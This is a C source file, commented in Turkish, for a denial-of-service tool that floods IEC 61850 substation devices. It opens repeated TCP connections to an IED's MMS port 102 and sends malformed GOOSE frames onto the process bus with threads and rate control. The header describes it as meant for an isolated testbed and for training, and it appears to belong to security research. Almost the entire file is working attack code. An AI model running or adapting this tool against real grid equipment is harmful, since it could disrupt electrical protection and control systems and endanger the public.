/*
 * ============================================================================
 *  dos_flood.c — MMS / GOOSE DoS (Flooding) araci (Vektor 6)
 * ============================================================================
 *  TESTBED / EGITIM AMACLIDIR. Yalnizca izole laboratuvar ortaminda
 *  (VLAN10 process bus + VLAN20 station bus) kullanilmalidir.
 *
 *  Modlar:
 *    mms   : Hedef IED'nin TCP/102 portuna cok sayida baglanti dener
 *            (baglanti seli). Amac MMS yanitini geciktirmek/dusurmek.
 *    goose : Yanlis/agir GOOSE cerceveleri ile process bus'i doldurur.
 *    both  : Ikisi birden.
 *
 *  Kullanim:
 *    ./dos_flood -m mms -t 10.10.20.212 -d 8 -n 8
 *    ./dos_flood -m goose -i eth0 -d 8 -n 4 -r 4000
 *    ./dos_flood -m both -t 10.10.20.212 -i eth0 -d 8 -n 6
 *
 *  Cikti:
 *    logs/attack_log.csv -> <ts>,dos,<mod>,attempts,ok,SENT
 * ============================================================================
 */
#define _GNU_SOURCE 1

#include <arpa/inet.h>
#include <errno.h>
#include <linux/if_ether.h>
#include <linux/if_packet.h>
#include <net/if.h>
#include <netinet/in.h>
#include <pthread.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/socket.h>
#include <sys/time.h>
#include <time.h>
#include <unistd.h>

#define ATTACK_LOG "logs/attack_log.csv"

static volatile int running = 1;
static volatile unsigned long mms_attempts = 0, mms_ok = 0;
static volatile unsigned long goose_sent = 0;

static char g_target[64] = "10.10.20.212";
static int g_port = 102;
static char g_iface[32] = "eth0";
static int g_ifindex = -1;
static int g_rate = 4000;
static int g_threads = 4;

static void on_sig(int s) { (void)s; running = 0; }

static void now_ts(char *buf, size_t len) {
  struct timeval tv;
  gettimeofday(&tv, NULL);
  struct tm *t = localtime(&tv.tv_sec);
  char base[32];
  strftime(base, sizeof(base), "%Y-%m-%dT%H:%M:%S", t);
  snprintf(buf, len, "%s.%03ld", base, tv.tv_usec / 1000);
}

static void *mms_worker(void *arg) {
  (void)arg;
  struct sockaddr_in sa;
  memset(&sa, 0, sizeof(sa));
  sa.sin_family = AF_INET;
  sa.sin_port = htons((uint16_t)g_port);
  inet_pton(AF_INET, g_target, &sa.sin_addr);

  while (running) {
    int fd = socket(AF_INET, SOCK_STREAM, 0);
    if (fd < 0) break;
    struct timeval tv = {0, 150000};
    setsockopt(fd, SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof(tv));
    setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
    __sync_fetch_and_add(&mms_attempts, 1);
    if (connect(fd, (struct sockaddr *)&sa, sizeof(sa)) == 0) {
      __sync_fetch_and_add(&mms_ok, 1);
      char junk[64] = {0};
      send(fd, junk, sizeof(junk), MSG_NOSIGNAL);
    }
    close(fd);
  }
  return NULL;
}

static void *goose_worker(void *arg) {
  (void)arg;
  int fd = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ALL));
  if (fd < 0) return NULL;

  struct sockaddr_ll dst;
  memset(&dst, 0, sizeof(dst));
  dst.sll_family = AF_PACKET;
  dst.sll_ifindex = g_ifindex;
  dst.sll_halen = 6;

  unsigned char frame[128];
  memset(frame, 0, sizeof(frame));
  const unsigned char dmac[6] = {0x01, 0x0c, 0xcd, 0x01, 0x00, 0x01};
  const unsigned char smac[6] = {0x02, 0x42, 0x09, 0x10, 0x00, 0x01};
  memcpy(frame, dmac, 6);
  memcpy(frame + 6, smac, 6);
  frame[12] = 0x88; frame[13] = 0xB8;   /* GOOSE */
  frame[14] = 0x80; frame[15] = 0x01;   /* AppID 0x8001 */
  frame[16] = 0x00; frame[17] = 0x70;   /* length */
  /* Govde: rastgele doldur (abone tarafinda ayristirma yuku) */
  for (int i = 18; i < 100; i++) frame[i] = (unsigned char)(i * 7);

  struct timespec ts_start, ts_now;
  clock_gettime(CLOCK_MONOTONIC, &ts_start);
  unsigned long budget_per_ms = (unsigned long)(g_rate / 1000 + 1);
  while (running) {
    unsigned long sent_this_ms = 0;
    struct timespec ms_start, ms_now;
    clock_gettime(CLOCK_MONOTONIC, &ms_start);
    while (running && sent_this_ms < budget_per_ms) {
      if (sendto(fd, frame, 100, 0, (struct sockaddr *)&dst, sizeof(dst)) >= 0)
        __sync_fetch_and_add(&goose_sent, 1);
      sent_this_ms++;
    }
    do {
      clock_gettime(CLOCK_MONOTONIC, &ms_now);
    } while ((ms_now.tv_sec - ms_start.tv_sec) * 1000000000L +
             (ms_now.tv_nsec - ms_start.tv_nsec) < 1000000L);
    clock_gettime(CLOCK_MONOTONIC, &ts_now);
    (void)ts_now; (void)ts_start;
  }
  close(fd);
  return NULL;
}

int main(int argc, char **argv) {
  const char *mode = "mms";
  int duration_s = 8;

  for (int i = 1; i < argc; i++) {
    if (strcmp(argv[i], "-m") == 0 && i + 1 < argc) mode = argv[++i];
    else if (strcmp(argv[i], "-t") == 0 && i + 1 < argc) snprintf(g_target, sizeof(g_target), "%s", argv[++i]);
    else if (strcmp(argv[i], "-p") == 0 && i + 1 < argc) g_port = atoi(argv[++i]);
    else if (strcmp(argv[i], "-i") == 0 && i + 1 < argc) snprintf(g_iface, sizeof(g_iface), "%s", argv[++i]);
    else if (strcmp(argv[i], "-d") == 0 && i + 1 < argc) duration_s = atoi(argv[++i]);
    else if (strcmp(argv[i], "-n") == 0 && i + 1 < argc) g_threads = atoi(argv[++i]);
    else if (strcmp(argv[i], "-r") == 0 && i + 1 < argc) g_rate = atoi(argv[++i]);
    else if (strcmp(argv[i], "-h") == 0) {
      printf("Kullanim: %s -m mms|goose|both [-t ip] [-p port] [-i iface] [-d s] [-n thread] [-r pps]\n", argv[0]);
      return 0;
    }
  }

  signal(SIGINT, on_sig);
  signal(SIGTERM, on_sig);

  int do_mms = strcmp(mode, "mms") == 0 || strcmp(mode, "both") == 0;
  int do_goose = strcmp(mode, "goose") == 0 || strcmp(mode, "both") == 0;

  if (do_goose) {
    int s = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ALL));
    if (s < 0) { perror("[HATA] AF_PACKET"); return 1; }
    struct ifreq ifr;
    memset(&ifr, 0, sizeof(ifr));
    snprintf(ifr.ifr_name, sizeof(ifr.ifr_name), "%s", g_iface);
    if (ioctl(s, SIOCGIFINDEX, &ifr) < 0) { perror("[HATA] SIOCGIFINDEX"); close(s); return 1; }
    g_ifindex = ifr.ifr_ifindex;
    close(s);
    if (g_ifindex < 0) { fprintf(stderr, "[HATA] arayuz yok: %s\n", g_iface); return 1; }
  }

  printf("========================================================\n");
  printf(" DoS FLOOD ARACI — yalnizca izole testbed ortami\n");
  printf("========================================================\n");
  printf(" Mod      : %s\n", mode);
  printf(" Hedef    : %s:%d\n", g_target, g_port);
  printf(" Arayuz   : %s (idx=%d)\n", g_iface, g_ifindex);
  printf(" Sure     : %d s\n", duration_s);
  printf(" Thread   : %d\n", g_threads);
  printf(" GOOSE hiz: %d pps\n", g_rate);
  printf("--------------------------------------------------------\n");

  pthread_t th[64];
  int n = g_threads > 64 ? 64 : g_threads;
  int created = 0;
  for (int i = 0; i < n; i++) {
    if (do_mms && pthread_create(&th[created++], NULL, mms_worker, NULL) != 0) break;
  }
  for (int i = 0; i < n; i++) {
    if (do_goose && pthread_create(&th[created++], NULL, goose_worker, NULL) != 0) break;
  }

  for (int i = 0; i < duration_s * 10 && running; i++) usleep(100000);
  running = 0;
  for (int i = 0; i < created; i++) pthread_join(th[i], NULL);
  usleep(200000);

  char ts[64];
  now_ts(ts, sizeof(ts));
  FILE *f = fopen(ATTACK_LOG, "a");
  if (f) {
    fprintf(f, "%s,dos,%s,%lu,%lu,%lu,SENT\n", ts, mode, mms_attempts, mms_ok, goose_sent);
    fclose(f);
  }

  printf("[BITTI] MMS deneme=%lu basarili=%lu | GOOSE gonderilen=%lu\n",
         mms_attempts, mms_ok, goose_sent);
  return 0;
}
